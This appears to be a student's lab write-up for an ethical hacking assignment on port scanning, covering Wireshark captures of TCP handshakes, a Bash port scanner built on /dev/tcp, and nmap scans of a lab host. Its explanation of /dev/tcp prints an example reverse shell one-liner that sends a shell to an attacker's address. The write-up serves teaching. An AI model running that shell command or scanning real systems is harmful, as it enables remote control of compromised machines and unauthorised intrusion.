# Assignment 2.1 - Port Scanning 1 (ETHACK)

## Contents

- [Deliverable 1: TCP Handshake (Wireshark Capture)](#deliverable-1-tcp-handshake-wireshark-capture)
- [Deliverable 2: Bash Script with Enhancements](#deliverable-2-bash-script-with-enhancements)
- [Deliverable 3: Understanding `/dev/tcp/host/port` in Bash](#deliverable-3-understanding-devtcphostport-in-bash)
- [NMAP Scanning](#nmap-scanning)
  - [Deliverable 4: Nmap Default Scan](#deliverable-4-nmap-default-scan)
  - [Deliverable 5: Find Another Open Port](#deliverable-5-find-another-open-port)
  - [Deliverable 6: Nmap Single Port Scan](#deliverable-6-nmap-single-port-scan)
  - [Deliverable 7: Limiting Nmap Host Discovery with `-Pn`](#deliverable-7-limiting-nmap-host-discovery-with-pn)

---

## Deliverable 1: TCP Handshake (Wireshark Capture)

1. **Task**: Capture the TCP handshake using Wireshark while running a port scan.
2. **Steps**:
   - Open **Wireshark** and set a display filter to monitor the specific port (e.g., `tcp.port == 80`).
   - Execute the **port scanning** command.
   - Observe the **SYN**, **SYN-ACK**, and **RST** flags as the TCP connection is established and torn down.
   - Capture a screenshot showing the interaction of TCP flags during the setup and teardown.

   **Hint**: You can filter traffic by the target IP address to make the capture cleaner if there is too much unrelated communication on the network.

![Deliverable 1 Port Scan 1](https://github.com/user-attachments/assets/c608a2ec-7a6e-42e6-8737-060d67cfdada)

---

## Deliverable 2: Bash Script with Enhancements

1. **Task**: Create and execute a Bash script that scans a list of hosts for open ports, with enhancements for error checking and improved output.
2. **Script**:
   Here's a simple Bash script that scans hosts and ports, saving results in CSV format.

   ```bash
   #!/bin/bash

   # Simple Port Scanner
   # Author: [Your Name]
   # Description: Scans a list of IPs for open ports.

   # Check for correct usage
   if [ $# -ne 2 ]; then
       echo "Usage: $0 <hostfile> <portfile>"
       exit 1
   fi

   hostfile=$1
   portfile=$2
   output_file="scan_results.csv"

   # Check if files exist
   [[ ! -f $hostfile ]] && { echo "Error: Host file not found!"; exit 1; }
   [[ ! -f $portfile ]] && { echo "Error: Port file not found!"; exit 1; }

   echo "Scanning... (results will be saved in $output_file)"
   echo "Host,Port,Status" > "$output_file"

   # Loop through hosts and ports
   while IFS= read -r host; do
       while IFS= read -r port; do
           if timeout .1 bash -c "echo >/dev/tcp/$host/$port" 2>/dev/null; then
               echo "$host,$port,Open" | tee -a "$output_file"
           else
               echo "$host,$port,Closed" >> "$output_file"
           fi
       done < "$portfile"
   done < "$hostfile"

   echo "Scan complete! Results saved in $output_file."

![Deliverbale 2 Port Scan 1](https://github.com/user-attachments/assets/213d5955-af69-42ef-b7ad-f7867a6177ec)

## Deliverable 3: Understanding /dev/tcp/host/port in Bash
**Explanation:**
In Kali Linux (and other Linux distributions), /dev/tcp/host/port is a special feature that allows you to make a TCP connection directly from the shell.

**How It Works:**

When you access /dev/tcp/host/port, Bash opens a TCP connection to the specified host and port.
Example command: echo "GET / HTTP/1.1" > /dev/tcp/example.com/80 will send a HTTP GET request to port 80 of example.com.
Security Implications:

This feature can be risky, as it may be used for creating reverse shells, allowing an attacker to remotely control a compromised system.
Example attack command: bash -i >& /dev/tcp/attacker_ip/attacker_port 0>&1 sends a shell connection to an attacker's IP.
Conclusion:

This feature is useful but can also pose security risks if used incorrectly. Always be cautious while using this feature in scripts.

## NMAP Scanning
### Deliverable 4: Nmap Default Scan
**Task:** Run an Nmap default scan against a target IP and observe the scan output in Wireshark.
**Command:**
`sudo nmap 10.0.5.31`
This will scan for common open ports and show SYN requests to ports 80 and 443.
In Wireshark, you will observe ICMP Echo Requests, SYN scans, and SYN-ACK responses.
Deliverable 4 Output:
![Deliverable 4 Port Scan 2](https://github.com/user-attachments/assets/0320d86b-5f74-459f-b3ca-2d12a119f807)

## Deliverable 5: Find Another Open Port
**Task:** Find another open port from the Nmap default scan and capture traffic in Wireshark.

**Steps:**
Look for open ports other than 80 or 443 in the Nmap output.
Set a Wireshark display filter to capture traffic for that open port.
Example Filter: `tcp.port == 8080` (for port 8080).

Deliverable 5 Output:
![Deliverable 5 Port Scan 1](https://github.com/user-attachments/assets/8849e8b8-ee63-453f-85a1-1e5a2283fb0c)
Nmap single port:
Restart a new wireshark capture and clear any display filters.  Run the following command:

-> sudo nmap 10.0.5.31 -p 3389

Look for traffic to and from port 3389.  Anything else is part of the default host discovery process.
Run the same command without sudo

## Deliverable 6: Nmap Single Port Scan
**Task:** Run a single port Nmap scan and observe traffic related to the port.

**Command:**
sudo nmap `10.0.5.31 -p 3389`
Look for traffic specific to port 3389 (used by RDP).
Note: Anything else is part of the host discovery process.

Deliverable 6 Output:

**With sudo: Nmap will be able to perform a full scan, including SYN scans, and might send more precise traffic for port 3389.**

**Without sudo: Nmap may be restricted to sending more limited types of scans and might show fewer results or traffic in Wireshark.**

## Deliverable 7: Limiting Nmap Host Discovery with -Pn
**Task:** Use the -Pn flag with Nmap to skip host discovery and perform a SYN scan.

**Command:** sudo nmap -Pn 10.0.5.31 -p 3389

This should produce only 3 packets:
SYN Packet from the client.
SYN-ACK Packet from the server (if port is open).
RST Packet to terminate the connection.

Deliverable 7 Output:
Capture a screenshot of the Wireshark output showing only the 3 packets as described above.

![Deliverable 7 Port Scan 1](https://github.com/user-attachments/assets/59287713-1e69-47dd-9689-bc0c30c4c45f)














